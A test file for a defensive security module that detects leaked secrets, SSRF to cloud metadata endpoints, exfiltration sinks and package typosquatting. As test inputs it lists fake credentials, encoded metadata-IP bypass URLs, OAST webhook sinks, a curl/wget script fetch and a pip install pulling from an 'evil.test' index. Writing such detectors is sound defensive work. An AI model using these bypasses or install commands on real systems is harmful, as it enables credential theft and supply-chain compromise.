import { describe, expect, test } from "bun:test";
import {
	extractUrlsFromText,
	findTyposquatTarget,
	inspectSupplyChainCommand,
	inspectUrlEgress,
	ipv4IntToString,
	parseHostToIpv4Int,
} from "../../../src/frosty/security/egress-guard";
import {
	inspectSecretsInText,
	isPlaceholderSecret,
	maskSecretPreview,
	scrubSecretsFromText,
} from "../../../src/frosty/security/secret-guard";
import { createDefaultShieldConfig, shouldBlockFinding } from "../../../src/frosty/security/types";

describe("frosty shield secret leak guard", () => {
	test("detects real cloud/AI/GitHub/PEM/DB secrets and masks previews", () => {
		const fakeAws = `AKIA${"Z7Q9M2X4K8R3P5N1"}`;
		const fakeGh = `ghp_${"A9b8C7d6E5f4G3h2J1k9M8n7P6q5R4s3T2u1"}`;
		const fakeAnthropic = `sk-ant-api03-${"Qp9Lm3Nx7Vr2Kt8Wy4Zc6Hb5Df1Gj0Mn8Pq2Rs4"}`;
		const fakePem = `-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ==\n-----END OPENSSH PRIVATE KEY-----`;
		const fakeDb = "postgres://admin:S3cur3P@ssW0rd99@prod-db.company.io:5432/app";

		const sample = [
			`const aws = "${fakeAws}";`,
			`const gh = "${fakeGh}";`,
			`const ant = "${fakeAnthropic}";`,
			fakePem,
			`const db = "${fakeDb}";`,
		].join("\n");

		const findings = inspectSecretsInText(sample, "src/config.ts");
		const ids = findings.map(f => f.ruleId);
		expect(ids).toContain("SHIELD-SEC-001");
		expect(ids).toContain("SHIELD-SEC-002");
		expect(ids).toContain("SHIELD-SEC-003");
		expect(ids).toContain("SHIELD-SEC-005");
		expect(ids).toContain("SHIELD-SEC-013");

		// Evidence must never contain raw secret verbatim
		for (const f of findings) {
			expect(f.evidence).not.toContain(fakeGh);
			expect(f.evidence).not.toContain(fakeAnthropic);
		}
		expect(maskSecretPreview(fakeGh)).toContain("…");
	});

	test("filters placeholder fixtures, env references, and localhost DB URLs", () => {
		expect(isPlaceholderSecret("sk_live_EXAMPLE_PLACEHOLDER_123456")).toBe(true);
		expect(isPlaceholderSecret("${API_SECRET_KEY}")).toBe(true);
		expect(isPlaceholderSecret("xxxxxxxxxxxxxxxxxxxxxxxx")).toBe(true);

		const benign = [
			`const api_secret = "your_api_secret_placeholder_value";`,
			`const db = "postgres://dev:password@localhost:5432/mydb";`,
			`const token = process.env.GITHUB_TOKEN;`,
		].join("\n");
		expect(inspectSecretsInText(benign, "src/example.ts")).toEqual([]);
	});

	test("scrubSecretsFromText redacts critical live secrets cleanly", () => {
		const fakeGh = `ghp_${"A9b8C7d6E5f4G3h2J1k9M8n7P6q5R4s3T2u1"}`;
		const res = scrubSecretsFromText(`Token is ${fakeGh} ok`);
		expect(res.redactedCount).toBe(1);
		expect(res.text).toBe("Token is [FROSTY-REDACTED:SHIELD-SEC-005] ok");
	});
});

describe("frosty shield egress, SSRF, and supply-chain guard", () => {
	test("defeats cloud metadata SSRF including decimal, hex, octal, and IPv4-mapped IPv6 bypasses", () => {
		expect(ipv4IntToString(parseHostToIpv4Int("2852039166")!)).toBe("169.254.169.254");
		expect(ipv4IntToString(parseHostToIpv4Int("0xa9fea9fe")!)).toBe("169.254.169.254");
		expect(ipv4IntToString(parseHostToIpv4Int("0251.0376.0251.0376")!)).toBe("169.254.169.254");
		expect(ipv4IntToString(parseHostToIpv4Int("[::ffff:169.254.169.254]")!)).toBe("169.254.169.254");
		expect(ipv4IntToString(parseHostToIpv4Int("[::ffff:a9fe:a9fe]")!)).toBe("169.254.169.254");

		const standard = createDefaultShieldConfig({});
		for (const url of [
			"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
			"http://2852039166/latest/meta-data/",
			"http://0xa9fea9fe/latest/meta-data/",
			"http://0251.0376.0251.0376/latest/meta-data/",
			"http://[::ffff:169.254.169.254]/latest/meta-data/",
			"http://metadata.google.internal/computeMetadata/v1/",
			"http://[fd00:ec2::254]/latest/meta-data/",
		]) {
			const findings = inspectUrlEgress(url, standard);
			expect(findings.map(f => f.ruleId)).toContain("SHIELD-SSRF-001");
			expect(findings.some(f => shouldBlockFinding(f, standard))).toBe(true);
		}
	});

	test("blocks OAST exfil sinks, honors allow/deny domain policies, and restricts private IPs in strict mode", () => {
		const standard = createDefaultShieldConfig({});
		const strict = { ...standard, mode: "strict" as const };

		expect(inspectUrlEgress("https://abc123.oast.live/leak", standard).map(f => f.ruleId)).toContain(
			"SHIELD-EGR-001",
		);
		expect(inspectUrlEgress("https://webhook.site/uuid", standard).map(f => f.ruleId)).toContain("SHIELD-EGR-001");

		const localFindings = inspectUrlEgress("http://127.0.0.1:3000/api", standard);
		expect(localFindings.map(f => f.ruleId)).toContain("SHIELD-SSRF-002");
		expect(localFindings.some(f => shouldBlockFinding(f, standard))).toBe(false);
		expect(localFindings.some(f => shouldBlockFinding(f, strict))).toBe(true);

		const allowlisted = { ...strict, allowedDomains: ["github.com"] };
		expect(inspectUrlEgress("https://api.github.com/repos/a/b", allowlisted)).toEqual([]);
		expect(inspectUrlEgress("https://example.org/foo", allowlisted).map(f => f.ruleId)).toContain("SHIELD-EGR-003");

		const denylisted = { ...standard, deniedDomains: ["bad.example"] };
		expect(inspectUrlEgress("https://sub.bad.example/x", denylisted).map(f => f.ruleId)).toContain("SHIELD-EGR-002");

		expect(extractUrlsFromText(`curl -s "https://api.github.com/v1" && wget http://example.com/a.sh`)).toEqual([
			"https://api.github.com/v1",
			"http://example.com/a.sh",
		]);
	});

	test("detects npm/PyPI typosquats and dependency-confusion flags while allowing legitimate installs", () => {
		expect(findTyposquatTarget("lodahs", "npm")).toBe("lodash");
		expect(findTyposquatTarget("expres", "npm")).toBe("express");
		expect(findTyposquatTarget("lodash", "npm")).toBeUndefined();
		expect(findTyposquatTarget("reqeusts", "pypi")).toBe("requests");
		expect(findTyposquatTarget("requests", "pypi")).toBeUndefined();

		expect(inspectSupplyChainCommand("npm install lodahs").map(f => f.ruleId)).toContain("SHIELD-SUP-001");
		expect(inspectSupplyChainCommand("pip install reqeusts").map(f => f.ruleId)).toContain("SHIELD-SUP-001");
		expect(
			inspectSupplyChainCommand("pip install mypkg --extra-index-url https://evil.test/simple").map(f => f.ruleId),
		).toContain("SHIELD-SUP-002");

		expect(inspectSupplyChainCommand("bun add zod typescript")).toEqual([]);
		expect(inspectSupplyChainCommand("pip install requests pydantic")).toEqual([]);
	});
});
